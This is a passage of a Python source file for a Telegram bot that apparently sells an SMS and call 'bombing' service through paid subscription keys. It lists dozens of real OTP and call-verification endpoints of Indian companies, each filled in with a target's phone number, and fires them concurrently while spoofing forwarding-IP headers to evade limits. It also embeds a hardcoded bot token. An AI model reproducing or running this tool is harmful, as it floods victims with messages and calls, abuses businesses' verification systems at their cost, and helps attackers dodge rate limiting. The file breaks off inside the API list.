#!/usr/bin/env python3
"""
Telegram Bot — Multi-API Runner (Normalized & Fixed)
"""

import functools
import hashlib
import html
import json
import os
import random
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta

import requests
import telebot
from telebot import types

# ============================================================
# CONFIG — Bot Token + Speed Settings
# ============================================================
API_TOKEN = os.environ.get("BOT_TOKEN", "9216771926:AAE-vAdO7ucHpk38c3sYJ-lPQKH3Hf1KCgU").strip()
if not API_TOKEN:
    try:
        from config_token import TOKEN as API_TOKEN
    except ImportError as exc:
        raise RuntimeError("Set BOT_TOKEN environment variable or provide config_token.py") from exc

MAX_WORKERS = 25
SMS_MAX_WORKERS = 40
DELAY_BETWEEN_ROUNDS = 0.5
SMS_DELAY_BETWEEN_ROUNDS = 0.2

# ============================================================
# ADMIN & CHANNEL CONFIG
# ============================================================
ADMIN_IDS = [8589034769]
ADMIN_DB_PATH = "admin_db.json"

REQUIRED_CHANNEL = "@ANSHTOOL"
CHANNEL_LINK = "https://t.me/ANSHTOOL"
WELCOME_IMAGE = "https://kommodo.ai/i/0mAj3kwgAv6JTlGxIia3"

# ============================================================
# PREMIUM EMOJIS & FORMATTING
# ============================================================
PREMIUM_EMOJIS = {
    "❌": "6267000941547885720",
    "✨": "6269454063658603729",
    "🔙": "5877629862306385808",
    "🪙": "6082612850159784041",
    "💎": "6266864696595323855",
    "✅": "6267008582294705964",
    "🗂️": "6208227612637009100",
    "🔗": "6129589862413638401",
    "🗑️": "6215262146297601181",
    "➕": "5897850551156084824",
    "📦": "5258134813302332906",
    "👑": "6235252066554484059",
    "📢": "6269365454188319459",
    "🎁": "5422427671835474966",
    "🎟️": "5422869288962784257",
    "📋": "5956561916573782596",
    "🎉": "6129579803600231171",
    "👤": "5258011929993026890",
    "📄": "5839323457015256759",
    "🏆": "5203934688258846576",
    "👇": "6147439566107186310",
    "⚠️": "5796587819455487031",
    "⭐": "6222151424164241981",
    "💫": "6222270343218733968",
    "🕒": "5269390539605710733",
    "💰": "5778605968208170641",
    "📁": "6208580981071288096",
    "👋": "6285289221531903643",
    "🎯": "5994750571041525522",
    "🔒": "5256131095094652290",
    "👥": "5424892626581091101",
    "🥇": "5422411664492362253",
    "🥈": "5258513401784573443",
    "🥉": "6265004494719816749",
    "⬇️": "5447203607294265305",
    "📤": "6334332924803941927",
    "🔹": "4960987402144318364",
    "🎫": "6030822047150512346",
    "🔥": "6269454063658603729",
    "⚡": "6222270343218733968",
    "💣": "6269454063658603729",
    "🛑": "6267000941547885720",
    "🚫": "6267000941547885720",
    "🛰️": "6235252066554484059",
    "📊": "5956561916573782596",
    "⏱️": "5269390539605710733",
    "🔄": "5877629862306385808",
    "🛡": "5256131095094652290",
    "🔓": "6267008582294705964",
    "📞": "6129589862413638401",
    "💥": "6129579803600231171",
    "🔑": "6030822047150512346",
    "🔐": "5256131095094652290",
}

SMALL_CAPS_MAP = {
    "a": "ᴀ", "b": "ʙ", "c": "ᴄ", "d": "ᴅ", "e": "ᴇ", "f": "ꜰ",
    "g": "ɢ", "h": "ʜ", "i": "ɪ", "j": "ᴊ", "k": "ᴋ", "l": "ʟ",
    "m": "ᴍ", "n": "ɴ", "o": "ᴏ", "p": "ᴘ", "q": "ǫ", "r": "ʀ",
    "s": "ꜱ", "t": "ᴛ", "u": "ᴜ", "v": "ᴠ", "w": "ᴡ", "x": "x",
    "y": "ʏ", "z": "ᴢ",
}


def small_caps(text: str) -> str:
    return "".join(SMALL_CAPS_MAP.get(ch.lower(), ch) for ch in text)


def esc(text) -> str:
    return html.escape(str(text if text is not None else ""))


def p_emoji(emoji_char: str) -> str:
    eid = PREMIUM_EMOJIS.get(emoji_char)
    if eid:
        return f'<tg-emoji emoji-id="{eid}">{esc(emoji_char)}</tg-emoji>'
    return esc(emoji_char)


def quote_html(inner_html: str, expandable: bool = False) -> str:
    tag = "<blockquote expandable>" if expandable else "<blockquote>"
    return f"{tag}{inner_html}</blockquote>"


def pick_best_reaction(text: str = "") -> str:
    t = (text or "").lower()
    if any(k in t for k in ["stop", "cancel", "ban", "unprotect"]):
        return "🫡"
    if any(k in t for k in ["plan", "vip", "admin", "key", "redeem", "account"]):
        return "👑"
    if any(k in t for k in ["mix", "bulk", "call", "bomb", "start", "protect"]):
        return "🔥"
    if any(k in t for k in ["status", "help"]):
        return "⚡"
    return random.choice(["🔥", "⚡", "👑", "❤️", "👍"])


bot = telebot.TeleBot(API_TOKEN)
admin_data = {}


class UserData:
    def __init__(self):
        self.users = {}


user_data = UserData()


def auto_react(chat_id: int, message_id: int, text: str = "", emoji: str | None = None):
    if not message_id:
        return
    chosen = emoji or pick_best_reaction(text)

    def _send():
        try:
            requests.post(
                f"https://api.telegram.org/bot{API_TOKEN}/setMessageReaction",
                json={
                    "chat_id": chat_id,
                    "message_id": message_id,
                    "reaction": [{"type": "emoji", "emoji": chosen}],
                    "is_big": True,
                },
                timeout=5,
            )
        except Exception:
            pass

    threading.Thread(target=_send, daemon=True).start()


def reply_quoted(message, body_html: str, reply_markup=None, expandable: bool = False):
    payload = quote_html(body_html, expandable=expandable)
    try:
        return bot.reply_to(message, payload, parse_mode="HTML", reply_markup=reply_markup)
    except Exception:
        return bot.send_message(message.chat.id, payload, parse_mode="HTML", reply_markup=reply_markup)


def send_quoted(chat_id: int, body_html: str, reply_markup=None, expandable: bool = False):
    return bot.send_message(
        chat_id,
        quote_html(body_html, expandable=expandable),
        parse_mode="HTML",
        reply_markup=reply_markup,
    )


def send_animated_quoted(chat_id: int, title: str, final_body_html: str, reply_markup=None, expandable: bool = False):
    frames = [
        quote_html(f"{p_emoji('✨')} <b>{esc(small_caps(title))}</b> <code>[■□□□□]</code>"),
        quote_html(f"{p_emoji('💫')} <b>{esc(small_caps(title))}</b> <code>[■■■□□]</code>"),
        quote_html(final_body_html, expandable=expandable),
    ]
    try:
        msg = bot.send_message(chat_id, frames[0], parse_mode="HTML")

        def _run():
            for idx, frame in enumerate(frames[1:], start=1):
                time.sleep(0.32)
                try:
                    bot.edit_message_text(
                        frame,
                        chat_id,
                        msg.message_id,
                        parse_mode="HTML",
                        reply_markup=reply_markup if idx == len(frames) - 1 else None,
                    )
                except Exception:
                    pass

        threading.Thread(target=_run, daemon=True).start()
        return msg
    except Exception:
        return send_quoted(chat_id, final_body_html, reply_markup=reply_markup, expandable=expandable)


# ============================================================
# ADMIN DATABASE
# ============================================================
class AdminDB:
    def __init__(self, db_path=ADMIN_DB_PATH):
        self.db_path = db_path
        self.lock = threading.Lock()
        self.data = self._load()

    def _load(self):
        try:
            with open(self.db_path, encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {
                "users": {},
                "banned": [],
                "admins": [],
                "broadcasts": 0,
                "total_bombs": 0,
                "verified": [],
                "keys": {},
                "subscriptions": {},
                "trials": {},
            }

    def _save(self):
        tmp_path = f"{self.db_path}.tmp"
        with open(tmp_path, "w", encoding="utf-8") as f:
            json.dump(self.data, f, indent=2)
        os.replace(tmp_path, self.db_path)

    def track_user(self, user_id, username, phone, mode):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data["users"]:
                self.data["users"][uid] = {
                    "username": username or "Unknown",
                    "first_seen": datetime.now().isoformat(),
                    "phone": phone,
                    "total_sessions": 0,
                    "total_hits": 0,
                    "total_ok": 0,
                    "total_fail": 0,
                    "total_rounds": 0,
                    "modes_used": [],
                    "last_active": datetime.now().isoformat(),
                    "last_phone": phone,
                    "last_mode": mode,
                }
            u = self.data["users"][uid]
            u["last_active"] = datetime.now().isoformat()
            u["last_phone"] = phone
            u["last_mode"] = mode
            u["total_sessions"] += 1
            if mode not in u["modes_used"]:
                u["modes_used"].append(mode)
            u["username"] = username or u["username"]
            self._save()

    def update_stats(self, user_id, ok, fail, rounds, total):
        with self.lock:
            uid = str(user_id)
            if uid in self.data["users"]:
                u = self.data["users"][uid]
                u["total_hits"] += total
                u["total_ok"] += ok
                u["total_fail"] += fail
                u["total_rounds"] += rounds
                u["last_active"] = datetime.now().isoformat()
            self.data["total_bombs"] += total
            self._save()

    def is_banned(self, user_id):
        with self.lock:
            return str(user_id) in self.data.get("banned", [])

    def is_admin(self, user_id):
        with self.lock:
            return str(user_id) in self.data.get("admins", []) or user_id in ADMIN_IDS

    def ban_user(self, user_id, admin_id):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data["banned"]:
                self.data["banned"].append(uid)
                self.data.setdefault("ban_log", []).append(
                    {
                        "user_id": uid,
                        "admin_id": admin_id,
                        "action": "ban",
                        "time": datetime.now().isoformat(),
                    }
                )
                self._save()
                return True
            return False

    def unban_user(self, user_id, admin_id):
        with self.lock:
            uid = str(user_id)
            if uid in self.data["banned"]:
                self.data["banned"].remove(uid)
                self.data.setdefault("ban_log", []).append(
                    {
                        "user_id": uid,
                        "admin_id": admin_id,
                        "action": "unban",
                        "time": datetime.now().isoformat(),
                    }
                )
                self._save()
                return True
            return False

    def get_all_users(self):
        with self.lock:
            return dict(self.data["users"])

    def get_user_count(self):
        with self.lock:
            return len(self.data["users"])

    def get_total_bombs(self):
        with self.lock:
            return self.data.get("total_bombs", 0)

    def verify_user(self, user_id):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data.get("verified", []):
                self.data.setdefault("verified", []).append(uid)
                self._save()
                return True
            return False

    def is_verified(self, user_id):
        with self.lock:
            return str(user_id) in self.data.get("verified", [])

    def generate_key(self, plan, created_by):
        with self.lock:
            self.data.setdefault("keys", {})
            raw = f"{plan}_{uuid.uuid4().hex}_{time.time()}_{random.randint(1000, 9999)}"
            key = hashlib.md5(raw.encode()).hexdigest()[:16].upper()
            key = "-".join([key[i : i + 4] for i in range(0, 16, 4)])
            cfg = {
                "standard": {"days": 30, "concurrent": 2, "hours": 8, "price": 99},
                "premium": {"days": 60, "concurrent": 5, "hours": 24, "price": 199},
                "vip": {"days": 99999, "concurrent": 99, "hours": 999, "price": 499},
            }.get(plan, {"days": 30, "concurrent": 2, "hours": 8, "price": 99})
            self.data["keys"][key] = {
                "plan": plan,
                "days": cfg["days"],
                "concurrent": cfg["concurrent"],
                "max_hours": cfg["hours"],
                "price": cfg["price"],
                "created_by": created_by,
                "created_at": datetime.now().isoformat(),
                "used": False,
            }
            self._save()
            return key

    def redeem_key(self, key, user_id):
        with self.lock:
            self.data.setdefault("keys", {})
            self.data.setdefault("subscriptions", {})
            uid = str(user_id)
            if key not in self.data["keys"]:
                return False, f"{p_emoji('❌')} Invalid key."
            k = self.data["keys"][key]
            if k["used"]:
                return False, f"{p_emoji('❌')} Key already used."
            now = datetime.now()
            expires = (now + timedelta(days=36500 if k["days"] >= 99999 else k["days"])).isoformat()
            self.data["subscriptions"][uid] = {
                "plan": k["plan"],
                "started_at": now.isoformat(),
                "expires_at": expires,
                "max_concurrent": k["concurrent"],
                "max_hours": k["max_hours"],
                "price": k["price"],
                "active": True,
            }
            k["used"] = True
            k["used_by"] = uid
            k["used_at"] = now.isoformat()
            self._save()
            return True, (
                f"{p_emoji('✅')} <b>{esc(small_caps('Plan Activated'))}</b> {p_emoji('🎉')}\n"
                f"{p_emoji('📋')} {esc(small_caps('Plan'))}: <b>{esc(k['plan'].upper())}</b>\n"
                f"{p_emoji('🕒')} {esc(small_caps('Duration'))}: {k['days']} days\n"
                f"{p_emoji('⚡')} {esc(small_caps('Concurrent'))}: {k['concurrent']}"
            )

    def get_subscription(self, user_id):
        with self.lock:
            uid = str(user_id)
            sub = self.data.get("subscriptions", {}).get(uid)
            if not sub:
                return None
            if sub.get("expires_at") and datetime.now() > datetime.fromisoformat(sub["expires_at"]):
                sub["active"] = False
                self._save()
                return None
            return sub


admin_db = AdminDB()


# ============================================================
# API CONFIG & WORKER
# ============================================================
class ApiConfig:
    def __init__(self, name, url, method="GET", headers=None, body=None, category="sms", delay_ms=0):
        self.name = name
        self.url = url
        self.method = method.upper()
        self.headers = headers or {"User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"}
        self.body = body
        self.category = category
        self.delay_ms = delay_ms

    def build_request(self, phone, duration=3):
        ts = str(int(time.time() * 1000))
        rand_id = uuid.uuid4().hex[:8]
        uid = uuid.uuid4().hex
        md5 = uid[:32]
        replacements = [
            ("{phone}", phone),
            ("{number}", phone),
            ("{duration}", str(duration)),
            ("{timestamp}", ts),
            ("{random_md5}", md5),
            ("{uuid}", uid),
            ("{random_id}", rand_id),
        ]
        url = self.url(phone) if callable(self.url) else self.url
        for k, v in replacements:
            url = url.replace(k, v)
        headers = dict(self.headers)
        spoof = ".".join(str(random.randint(1, 254)) for _ in range(4))
        headers.setdefault("X-Forwarded-For", spoof)
        headers.setdefault("Client-IP", spoof)
        if self.method == "POST":
            raw_body = self.body(phone) if callable(self.body) else (self.body or "")
            for k, v in replacements:
                raw_body = raw_body.replace(k, v)
            return requests.Request("POST", url, headers=headers, data=raw_body)
        return requests.Request("GET", url, headers=headers)


RAW_DICT_APIS = [
    {"name": "Lenskart", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phoneCode":"+91","telephone":"{p}"}}'},
    {"name": "NoBroker", "url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}&countryCode=IN"},
    {"name": "PharmEasy", "url": "https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Wakefit", "url": "https://api.wakefit.co/api/consumer-sms-otp/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Byjus", "url": "https://api.byjus.com/v2/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Hungama", "url": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobileNo":"{p}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}'},
    {"name": "MeruCab", "url": "https://merucabapp.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"mobile_number={p}"},
    {"name": "Doubtnut", "url": "https://api.doubtnut.com/v4/student/login", "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"}, "data": lambda p: f'{{"phone_number":"{p}","language":"en"}}'},
    {"name": "PenPencil", "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"}, "data": lambda p: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{p}"}}'},
    {"name": "Snitch", "url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile_number":"+91{p}"}}'},
    {"name": "DaycoIndia", "url": "https://ekyc.daycoindia.com/api/nscript_functions.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda p: f"api=send_otp&brand=dayco&mob={p}&resend_otp=resend_otp"},
    {"name": "BeepKart", "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","city":362}}'},
    {"name": "LendingPlate", "url": "https://lendingplate.com/api.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda p: f"mobiles={p}&resend=Resend"},
    {"name": "BikeFixup", "url": "https://api.bikefixup.com/api/v2/send-registration-otp", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda p: f'{{"phone":"{p}","app_signature":"4pFtQJwcz6y"}}'},
    {"name": "WellAcademy", "url": "https://wellacademy.in/store/api/numberLoginV2", "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "data": lambda p: f'{{"contact_no":"{p}"}}'},
    {"name": "ServeTel", "url": "https://api.servetel.in/v1/auth/otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=utf-8"}, "data": lambda p: f"mobile_number={p}"},
    {"name": "GoPinkCabs", "url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda p: f"check_mobile_number=1&contact={p}"},
    {"name": "Shemaroome", "url": "https://www.shemaroome.com/users/resend_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda p: f"mobile_no=%2B91{p}"},
    {"name": "Cossouq", "url": "https://www.cossouq.com/mobilelogin/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"mobilenumber={p}&otptype=register"},
    {"name": "MyImagineStore", "url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}, "data": lambda p: f"mobile={p}"},
    {"name": "Otpless", "url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","selectedCountryCode":"+91"}}'},
    {"name": "MyHubble", "url": "https://api.myhubble.money/v1/auth/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phoneNumber":"{p}","channel":"SMS"}}'},
    {"name": "TataCapBiz", "url": "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobileNumber":"{p}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}}'},
    {"name": "DealShare", "url": "https://services.dealshare.in/userservice/api/v1/user-login/send-login-code", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","hashCode":"k387IsBaTmn"}}'},
    {"name": "Snapmint", "url": "https://api.snapmint.com/v1/public/sign_up", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "HousingCom", "url": "https://login.housing.com/api/v2/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","country_url_name":"in"}}'},
    {"name": "RentoMojo", "url": "https://www.rentomojo.com/api/RMUsers/isNumberRegistered", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Khatabook", "url": "https://api.khatabook.com/v1/auth/request-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","app_signature":"wk+avHrHZf2"}}'},
    {"name": "Netmeds", "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Nykaa", "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"source=sms&app_version=3.0.9&mobile_number={p}&platform=ANDROID&domain=nykaa"},
    {"name": "RummyCircle", "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","isPlaycircle":false}}'},
    {"name": "Animall", "url": "https://animall.in/zap/auth/login", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","signupPlatform":"NATIVE_ANDROID"}}'},
    {"name": "PenPencilV3", "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Entri", "url": "https://entri.app/api/v3/users/check-phone/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Cosmofeed", "url": "https://prod.api.cosmofeed.com/api/user/authenticate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","version":"1.4.28"}}'},
    {"name": "Aakash", "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile_number":"{p}","activity_type":"aakash-myadmission"}}'},
    {"name": "Revv", "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","deviceType":"website"}}'},
    {"name": "DeHaat", "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","client_id":"kisan-app"}}'},
    {"name": "A23Games", "url": "https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","device_id":"android123","model":"Google,Android SDK built for x86,10"}}'},
    {"name": "Spencers", "url": "https://jiffy.spencers.in/user/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "PayMeIndia", "url": "https://api.paymeindia.in/api/v2/authentication/phone_no_verify/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","app_signature":"S10ePIIrbH3"}}'},
    {"name": "ShoppersStop", "url": "https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","type":"SIGNIN_WITH_MOBILE"}}'},
    {"name": "HyugaAuth", "url": "https://hyuga-auth-service.pratech.live/v1/auth/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "BigCash", "url": lambda p: f"https://www.bigcash.live/sendsms.php?mobile={p}&ip=192.168.1.1", "method": "GET", "headers": {"Referer": "https://www.bigcash.live/games/poker"}, "data": None},
    {"name": "LifestyleStores", "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"signInMobile":"{p}","channel":"sms"}}'},
    {"name": "WorkIndia", "url": lambda p: f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={p}&version_number=623", "method": "GET", "headers": {}, "data": None},
    {"name": "PokerBaazi", "url": "https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","mfa_channels":"phno"}}'},
    {"name": "My11Circle", "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp", "method": "POST", "headers": {"Content-Type": "application/json;charset=UTF-8"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "MamaEarth", "url": "https://auth.mamaearth.in/v1/auth/initiate-signup", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "HomeTriangle", "url": "https://hometriangle.com/api/partner/xauth/signup/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "WellnessForever", "url": "https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: 'method=firstRegisterApi&data={"customerMobile":"' + p + '","generateOtp":"true"}'},
    {"name": "HealthMug", "url": "https://api.healthmug.com/account/createotp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Vyapar", "url": lambda p: f"https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={p}", "method": "GET", "headers": {}, "data": None},
    {"name": "Kredily", "url": "https://app.kredily.com/ws/v1/accounts/send-otp/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "TataMotors", "url": "https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","sendOtp":"true"}}'},
    {"name": "Moglix", "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","buildVersion":"24.0"}}'},
    {"name": "MyGov", "url": lambda p: f"https://auth.mygov.in/regapi/register_api_ver1/?&api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={p}&gender=male", "method": "GET", "headers": {}, "data": None},
    {"name": "TrulyMadly", "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","locale":"IN"}}'},
    {"name": "Apna", "url": "https://production.apna.co/api/userprofile/v1/otp/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","hash_type":"play_store"}}'},
    {"name": "CodFirm", "url": lambda p: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{p}&email=&storeUrl=bellavita1.myshopify.com", "method": "GET", "headers": {}, "data": None},
    {"name": "Swipe", "url": "https://app.getswipe.in/api/user/mobile_login", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","resend":true}}'},
    {"name": "MoreRetail", "url": "https://omni-api.moreretail.in/api/v1/login/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","hash_key":"XfsoCeXADQA"}}'},
    {"name": "CountryDelight", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","platform":"Android","mode":"new_user"}}'},
    {"name": "AstroSage", "url": lambda p: f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={p}", "method": "GET", "headers": {}, "data": None},
    {"name": "Rapido", "url": "https://customer.rapido.bike/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "TooToo", "url": "https://tootoo.in/graphql", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: '{"query":"query sendOtp($mobile_no: String!, $resend: Int!) { sendOtp(mobile_no: $mobile_no, resend: $resend) { success __typename } }","variables":{"mobile_no":"' + p + '","resend":0}}'},
    {"name": "ConfirmTkt", "url": lambda p: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={p}", "method": "GET", "headers": {}, "data": None},
    {"name": "BetterHalf", "url": "https://api.betterhalf.ai/v2/auth/otp/send/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","isd_code":"91"}}'},
    {"name": "Charzer", "url": "https://api.charzer.com/auth-service/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}","appSource":"CHARZER_APP"}}'},
    {"name": "NuvamaWealth", "url": "https://nma.nuvamawealth.com/edelmw-content/content/otp/register", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobileNo":"{p}","emailID":"test@example.com"}}'},
    {"name": "Mpokket", "url": "https://web-api.mpokket.in/registration/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "ShipRocket", "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobileNumber":"{p}"}}'},
    {"name": "GoKwik", "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","country":"in"}}'},
    {"name": "NewMe", "url": "https://prodapi.newme.asia/web/otp/request", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"mobile_number":"{p}","resend_otp_request":true}}'},
    {"name": "Univest", "url": lambda p: f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={p}", "method": "GET", "headers": {}, "data": None},
    {"name": "Smytten", "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: f'{{"phone":"{p}","email":"test@example.com"}}'},
    {"name": "CaratLane", "url": "https://www.caratlane.com/cg/dhevudu", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: '{"query":"mutation {SendOtp(input: {mobile: \\"' + p + '\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}) {status {message code}}}}"}'},
]


def get_all_apis():
    apis = [
        ApiConfig("Swiggy_Call", "https://profile.swiggy.com/api/v3/app/request_call_verification", "POST", {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("ThakurBombCyber", "https://thakur-bombcyber.kundanjha7782.workers.dev/?mobile={phone}", "GET", None, None, "sms"),
